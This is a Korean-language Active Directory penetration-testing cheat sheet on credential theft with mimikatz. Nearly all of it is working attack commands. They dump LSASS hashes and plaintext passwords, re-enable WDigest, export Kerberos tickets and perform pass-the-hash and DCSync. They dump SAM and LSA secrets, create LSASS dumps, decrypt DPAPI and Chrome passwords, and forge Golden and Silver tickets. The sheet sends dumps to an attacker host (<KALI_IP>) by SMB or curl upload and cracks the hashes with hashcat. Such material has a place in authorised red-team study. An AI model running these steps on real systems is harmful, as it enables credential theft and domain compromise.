# Mimikatz

# AD 내부침투 — mimikatz

---

## 개념

mimikatz는 Windows 자격증명 덤프의 사실상 표준 도구다. LSASS(Local Security Authority Subsystem Service) 프로세스 메모리에서 로그온한 사용자의 NTLM 해시, Kerberos 티켓, 평문 패스워드(WDigest 활성 시), DPAPI 키 등을 추출한다.

LSASS 메모리를 읽으려면 보통 관리자 권한과 SeDebugPrivilege가 필요하다. 관리자 권한으로 연 셸에서 Mimikatz를 실행한 다음 `privilege::debug`로 해당 권한을 활성화한다. UAC가 활성화된 환경에서는 관리자 계정으로 로그인한 것만으로 충분하지 않으므로 셸을 **관리자로 실행**해야 한다. LSA 보호(PPL) 또는 Credential Guard가 켜져 있으면 관리자 권한만으로도 LSASS 자격증명을 읽지 못할 수 있다.

Windows 8.1/Server 2012 R2 이후부터 WDigest가 기본 비활성화되어 평문 패스워드 추출이 차단되었다. 그러나 레지스트리 수정으로 WDigest를 활성화한 뒤 피해자가 재로그인하면 이후 다시 평문 패스워드를 추출할 수 있다.

AV/EDR에서 mimikatz.exe나 LSASS 메모리 접근을 탐지하는 경우가 많다. 메모리 로드, 이름 변경, LSASS 덤프 후 오프라인 파싱 등은 별도 방법이지만 탐지나 차단을 피한다고 보장할 수 없다.

---

## 기본 설정

실행 위치를 먼저 구분한다. `mimikatz #`는 Mimikatz 내부 프롬프트이며, 아래의 `privilege::debug` 같은 명령은 PowerShell에 직접 입력하지 않는다.

`mimikatz.exe`는 Windows 기본 설치 파일이 아니다. 아래 직접 실행 방법은 대상 Windows에 파일이 이미 있고, 관리자 권한으로 실행할 수 있을 때만 사용한다. 파일이 없다면 Mimikatz 명령은 건너뛰고 아래 **LSASS 메모리 덤프 (오프라인 파싱)** 절의 Windows 덤프 생성 → Kali 전송 → `pypykatz` 분석 순서로 진행한다. 이 방법에는 대상 Windows의 `mimikatz.exe`가 필요하지 않다. 다만 LSASS 접근에 필요한 권한이나 LSA 보호 설정은 별도로 확인해야 한다.

```powershell
# 대상 Windows: 관리자 권한 PowerShell에서 실행
cd C:\Tools\mimikatz\x64       # 파일이 있을 때만; 실제 mimikatz.exe가 있는 폴더로 변경
.\mimikatz.exe
```

```text
# mimikatz # 프롬프트에서 한 줄씩 실행
privilege::debug
# -> Privilege '20' OK  (성공)
# -> ERROR kuhl_m_privilege_simple ; RtlAdjustPrivilege (20) c0000061 (관리자 권한/정책 확인)

# 버전 확인
version

# 종료
exit
```

한 번에 실행하려면 관리자 PowerShell에서 다음과 같이 Mimikatz 명령을 인수로 전달한다.

```powershell
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
```

---

## LSASS 자격증명 덤프 (핵심)

가장 많이 쓰는 명령이다. 접근 가능한 LSASS 로그온 세션의 자격증명을 출력한다. 위 기본 설정대로 `mimikatz #` 프롬프트에 들어가서 실행한다.

```text
# 전체 자격증명 덤프
sekurlsa::logonpasswords

# 출력 항목
# - Username, Domain
# - NTLM/NT 해시 (MSV 패키지의 NTLM 항목)
# - SHA1 해시
# - 평문 패스워드 (WDigest 활성 시)
# - Kerberos 관련 자격증명 (티켓 파일로 저장하려면 아래 Kerberos 티켓 추출 참고)

# 특정 패키지만 (속도 빠름)
sekurlsa::msv          # MSV 자격증명 (출력의 NTLM 항목 확인)
sekurlsa::wdigest      # WDigest 평문 패스워드
sekurlsa::kerberos     # Kerberos 자격증명
sekurlsa::tspkg        # TS 패키지
sekurlsa::credman      # 자격증명 관리자
sekurlsa::dpapi        # DPAPI 마스터 키
```

---

## WDigest 평문 패스워드 활성화 (Windows 10+)

Windows 10 이후 WDigest가 기본 비활성화되어 있다. 레지스트리 수정으로 다시 활성화하면 이후 로그인한 사용자의 평문 패스워드를 추출할 수 있다. 재부팅 없이 적용되지만, 현재 이미 로그인된 세션에는 효과가 없어 재로그인을 기다려야 한다.

```text
# Mimikatz 내부 프롬프트에서 직접 수정
misc::wdigest
```

```cmd
:: 또는 대상 Windows의 관리자 CMD에서 레지스트리 직접 수정
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest ^
  /v UseLogonCredential /t REG_DWORD /d 1 /f

:: 확인
reg query HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential
```

```text
# 이후 새 로그온 세션에 한해 Mimikatz 내부에서 확인
sekurlsa::wdigest
```

---

## Kerberos 티켓 추출

```text
# 모든 세션의 티켓을 kirbi 파일로 저장
sekurlsa::tickets /export

# 현재 세션 티켓 목록 + 저장
kerberos::list /export

# 특정 LUID 세션의 티켓 (klist 결과에서 LUID 확인)
sekurlsa::tickets /export /luid:0x1234

# TGT 확인: sekurlsa::tickets 출력에서 Server Name이 krbtgt인 항목 확인
```

```powershell
# 필터링이 필요하면 Mimikatz 내부가 아닌 Windows PowerShell에서 실행
.\mimikatz.exe "privilege::debug" "sekurlsa::tickets" "exit" | Select-String 'krbtgt'
```

---

## Pass-the-Hash

```text
# 새 프로세스 실행 (현재 세션 영향 없음)
sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:<NTLM> /run:cmd.exe
sekurlsa::pth /user:john /domain:corp.local /ntlm:<NTLM> /run:powershell.exe

# 로컬 계정
sekurlsa::pth /user:Administrator /domain:. /ntlm:<NTLM> /run:cmd.exe

# AES 키 사용 (대상 환경과 인증 방식이 지원할 때)
sekurlsa::pth /user:Administrator /domain:corp.local /aes256:<AES256> /run:cmd.exe
```

---

## SAM 덤프 (로컬 계정 해시)

```text
# SYSTEM 권한으로 승격 후 SAM 덤프
token::elevate
lsadump::sam

# LSA secrets (서비스 계정 패스워드, 캐시된 크레덴셜 등)
lsadump::secrets

# 캐시된 도메인 자격증명 (오프라인 로그인 시 사용되는 자격증명)
lsadump::cache
```

---

## DCSync (원격 해시 추출)

DC에서 실행할 필요 없이, DCSync 권한(Domain Admin 또는 직접 부여된 복제 권한)으로 원격에서 해시를 추출한다.

```text
# 특정 계정 해시
lsadump::dcsync /domain:corp.local /user:Administrator
lsadump::dcsync /domain:corp.local /user:krbtgt

# 전체 도메인 덤프
lsadump::dcsync /domain:corp.local /all /csv
```

---

## LSASS 메모리 덤프 (오프라인 파싱)

대상 Windows에서 LSASS 메모리를 `lsass.dmp` 파일로 저장하고, 파일을 Kali로 옮겨 `pypykatz`로 파싱하는 방법이다. `mimikatz.exe` 대신 덤프 파일을 이용하는 흐름이며, 덤프 생성 자체도 권한과 보안 설정에 따라 차단되거나 탐지될 수 있다. 아래 방법 중 **하나**로 덤프 파일을 만든다.

```text
:: Task Manager (GUI)
:: 세부 정보 탭 -> lsass.exe 우클릭 -> 덤프 파일 만들기
:: 화면에 표시된 저장 경로를 확인 (예: C:\Users\<user>\AppData\Local\Temp\lsass.DMP)
```

```powershell
# procdump (Sysinternals; 대상 Windows 관리자 PowerShell)
New-Item -ItemType Directory -Force C:\Temp | Out-Null
.\procdump.exe -ma lsass.exe C:\Temp\lsass.dmp
.\procdump.exe -ma -r lsass.exe C:\Temp\lsass.dmp   # 복제본 덤프; 두 명령 중 하나만 실행
```

```powershell
# comsvcs.dll (Windows 기본 내장; 대상 Windows 관리자 PowerShell)
New-Item -ItemType Directory -Force C:\Temp | Out-Null
$lsassProcessId = (Get-Process lsass).Id
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lsassProcessId C:\Temp\lsass.dmp full
```

```cmd
:: GUI 없이 CMD에서 PID를 확인한 뒤, <PID>를 실제 숫자로 바꿔 실행
tasklist /fi "imagename eq lsass.exe"
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\Temp\lsass.dmp full
```

기존의 `createdump` 메모도 확인이 필요하다. `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\createdump.exe -u -f lsass.dmp <PID>`는 일반적인 Windows .NET Framework 기본 경로의 실행 예시로 사용하기 어렵다. 실제 환경에서 파일과 지원 옵션을 확인한 경우에만 사용한다.

```powershell
# 대상 Windows: 덤프 파일이 실제로 만들어졌는지 확인
Get-Item C:\Temp\lsass.dmp | Select-Object FullName,Length
```

파일을 Kali로 옮기는 예시다. `<KALI_IP>`와 대상 Windows의 덤프 경로는 실제 값으로 바꾼다. GUI로 만든 덤프라면 화면에 표시된 경로의 파일을 복사한다. 기존 [Windows → Linux 파일 전송 치트시트](https://github.com/jaejun835/Cheat_Sheet/blob/main/common/file-transfer/windows-to-linux.md)의 SMB 공유와 HTTP 업로드 방법을 LSASS 덤프에 적용한다. **한 가지 방법을 골라** 전송한 뒤 원본과 SHA-256이 같은지 확인한다.

```bash
# 방법 1 — Kali 터미널 A: 덤프 파일을 받을 SMB 공유 서버 실행 (켜 둔다)
mkdir -p /tmp/loot
impacket-smbserver share /tmp/loot -smb2support
```

```powershell
# 방법 1 — 대상 Windows 관리자 PowerShell: 원본 해시 확인 후 새로운 파일명으로 복사
(Get-FileHash C:\Temp\lsass.dmp -Algorithm SHA256).Hash
Copy-Item -LiteralPath C:\Temp\lsass.dmp -Destination '\\<KALI_IP>\share\lsass-new.dmp' -ErrorAction Stop
```

```bash
# 방법 1 — Kali 터미널 B: 정확한 바이트 수와 SHA-256 확인
stat -c '%s' /tmp/loot/lsass-new.dmp
sha256sum /tmp/loot/lsass-new.dmp
```

`Copy-Item`이 네트워크 오류를 출력했다면 파일 크기가 같아도 전송 성공으로 간주하지 않는다. 원본과 SHA-256이 다르면 그 파일을 분석하지 않는다. SMB 전송이 계속 실패하면 아래의 기존 HTTP 업로드 방법을 사용한다.

```bash
# 방법 2 — Kali 터미널 A: uploadserver 준비 후 실행 (켜 둔다)
python3 -m venv /tmp/uploadserver-venv
/tmp/uploadserver-venv/bin/python -m pip install uploadserver
mkdir -p /tmp/loot-http
cd /tmp/loot-http
/tmp/uploadserver-venv/bin/python -m uploadserver 8000
```

```powershell
# 방법 2 — 대상 Windows 관리자 PowerShell: Windows에 내장된 curl.exe로 업로드
(Get-FileHash C:\Temp\lsass.dmp -Algorithm SHA256).Hash
curl.exe -f -sS -F "files=@C:\Temp\lsass.dmp" http://<KALI_IP>:8000/upload
if ($LASTEXITCODE -ne 0) { throw 'upload fail' }
```

```bash
# 방법 2 — Kali 터미널 B: 새 파일 확인
stat -c '%s' /tmp/loot-http/lsass.dmp
sha256sum /tmp/loot-http/lsass.dmp
```

`uploadserver`의 현재 업로드 필드 이름은 `files`다. 기존 전송 치트시트의 `WebClient.UploadFile(...)` 한 줄은 이 필드 이름을 지정하지 않으므로, 해당 서버에는 위 `curl.exe -F "files=@..."` 명령을 사용한다. 원본과 파일 크기 및 SHA-256이 일치할 때만 다음 단계로 진행한다.

```bash
# Kali 터미널 B: 선택한 전송 방법의 파일을 분석 (둘 중 하나)
pypykatz lsa minidump /tmp/loot/lsass-new.dmp
pypykatz lsa minidump /tmp/loot-http/lsass.dmp
```

Kali/공격 머신에서 `pypykatz: command not found`가 나오면 덤프 파일 문제가 아니라 분석 도구가 설치되지 않은 것이다. 배포판 저장소에 패키지가 있으면 아래처럼 설치한다.

```bash
# Kali/공격 머신: 패키지가 제공되는 환경에서 실행
sudo apt update
sudo apt install python3-pypykatz
```

패키지를 찾지 못하거나 관리자 권한이 없다면 Python 가상환경에 설치한다. 이 방법은 시스템 Python을 직접 변경하지 않는다.

```bash
python3 -m venv ~/pypykatz-venv
~/pypykatz-venv/bin/python -m pip install pypykatz
~/pypykatz-venv/bin/pypykatz lsa minidump /tmp/loot/lsass-new.dmp
```

```bash
# Kali: SMB 방법을 선택했다면 새 파일 분석
ls -lh /tmp/loot/lsass-new.dmp
pypykatz lsa minidump /tmp/loot/lsass-new.dmp
pypykatz lsa minidump /tmp/loot/lsass-new.dmp --json   # JSON 출력
```

`pypykatz` 출력의 `msv` → `NT` 값은 NT 해시다. 이 값은 아래 **출력 해석 / NT 해시 크래킹** 절로 이어서 확인한다. `lsass.dmp` 파일 자체를 Hashcat에 넣는 것은 아니다.

---

## 레지스트리 하이브 저장 및 분석 (LSASS 메모리 덤프와 별개)

SAM/SYSTEM/SECURITY는 LSASS의 메모리 덤프 파일이 아니라 Windows 레지스트리 하이브다. 아래는 기존의 `impacket-secretsdump` 경로다. 자세한 설명은 [SAM/SYSTEM 덤프 치트시트](https://github.com/jaejun835/Cheat_Sheet/blob/main/windows/privilege-escalation/sam-system-dump.md)를 참고한다.

```cmd
:: 대상 Windows 관리자 CMD에서 실행
if not exist C:\Temp mkdir C:\Temp
reg save HKLM\SYSTEM C:\Temp\system.hive
reg save HKLM\SAM C:\Temp\sam.hive
reg save HKLM\SECURITY C:\Temp\security.hive
```

```powershell
# 대상 Windows: Kali SMB 공유 서버가 위에서 실행 중일 때 세 파일 전송
Copy-Item C:\Temp\system.hive,C:\Temp\sam.hive,C:\Temp\security.hive -Destination '\\<KALI_IP>\share\'
```

```bash
# Kali에서 hive 파일 파싱
cd /tmp/loot
impacket-secretsdump -system system.hive -sam sam.hive -security security.hive LOCAL
```

---

## 자격증명 관리자 덤프

```text
# Windows 자격증명 저장소
sekurlsa::credman

# DPAPI 마스터 키 (브라우저 저장 패스워드 복호화에 사용)
sekurlsa::dpapi

# 시스템 DPAPI 키 추출
lsadump::dpapi /system

# 사용자 DPAPI 보호 데이터 복호화
dpapi::cred /in:C:\Users\john\AppData\Roaming\Microsoft\Credentials\<GUID>
dpapi::chrome /in:"%localappdata%\Google\Chrome\User Data\Default\Login Data"
```

---

## Golden / Silver Ticket 생성

```text
# Golden Ticket 생성 + 주입 (Mimikatz 프롬프트에서 한 줄로 입력)
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX /krbtgt:<KRBTGT_NTLM> /id:500 /groups:512,513,518,519,520 /ptt

# Silver Ticket 생성 + 주입 (Mimikatz 프롬프트에서 한 줄로 입력)
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX /target:server01.corp.local /service:CIFS /rc4:<서비스계정_NTLM> /ptt
```

---

## 원격 실행 (Linux)

```bash
# impacket-secretsdump (자격증명 있을 때)
impacket-secretsdump corp.local/Administrator:'Password1!'@<IP>

# NTLM 해시로
impacket-secretsdump -hashes :<NTLM> corp.local/Administrator@<IP>

# Kerberos 인증
export KRB5CCNAME=admin.ccache
impacket-secretsdump -k -no-pass corp.local/Administrator@dc.corp.local

# 특정 계정만
impacket-secretsdump -just-dc-user krbtgt corp.local/Administrator:'Password1!'@<DC_IP>
```

---

## 출력 해석

```
# sekurlsa::logonpasswords 출력 예시
Authentication Id : 0 ; 996 (00000000:000003e4)
Session           : Service from 0
User Name         : CORP$               <- 컴퓨터 계정
Domain            : CORP
...
         * Username : john
         * Domain   : CORP
         * NTLM     : <32자리 16진수 = 16바이트 NT 해시>
         * SHA1     : <40자리 16진수 = 20바이트 SHA1 값>
         * Password : (null)            <- WDigest 비활성 시
         * Password : Password1!       <- WDigest 활성 시 평문
```

`NTLM` 항목의 32자리 16진수 값이 Hashcat 모드 `1000`에 넣을 NT 해시다. 사용자 이름, `NTLM :` 표시, `SHA1` 값, `lsass.dmp` 파일은 함께 넣지 않는다. `Password`에 실제 평문이 보인다면 이미 비밀번호가 나온 것이므로 그 값은 크래킹할 필요가 없다.

---

## NT 해시 크래킹 (Kali)

Mimikatz 출력의 `NTLM` 또는 Pypykatz 출력의 `msv` → `NT` 값 **한 개**를 해시 파일의 한 줄에 저장한다. `<NT_HASH>`를 실제 32자리 16진수 값으로 바꾼다.

```bash
# Kali 터미널
printf '%s\n' '<NT_HASH>' > ntlm.hash
cat ntlm.hash
hashcat -m 1000 -a 0 ntlm.hash /usr/share/wordlists/rockyou.txt
hashcat -m 1000 ntlm.hash --show
```

`-m 1000`은 NTLM/NT 해시, `-a 0`은 워드리스트 공격이다. 여러 NT 해시를 모았다면 한 줄에 하나씩 저장한다. `lsadump::cache`의 DCC2는 모드 `2100`, 네트워크에서 캡처한 NetNTLMv2는 모드 `5600`이므로 이 명령과 구분한다. 추가 룰과 해시 종류는 [Windows/AD 해시별 크래킹](https://github.com/jaejun835/Cheat_Sheet/blob/main/common/password-cracking/hash-types/windows-ad.md#ntlm-mode-1000) 및 [Hashcat 치트시트](https://github.com/jaejun835/Cheat_Sheet/blob/main/common/password-cracking/hashcat.md)를 참고한다.

---

## 흐름

대상 Windows 관리자 PowerShell → `mimikatz.exe` 실행 → `mimikatz #`에서 `privilege::debug` → `sekurlsa::logonpasswords` → `NTLM` 값 확인 → Kali에서 `hashcat -m 1000`으로 크래킹. 다른 경로는 Windows에서 `lsass.dmp` 생성 → Kali로 전송 → `pypykatz lsa minidump` → `NT` 값 확인 → 같은 Hashcat 명령이다. 확보한 해시/티켓은 상황에 따라 PtH / PtT / DCSync 등으로 이어질 수 있다.
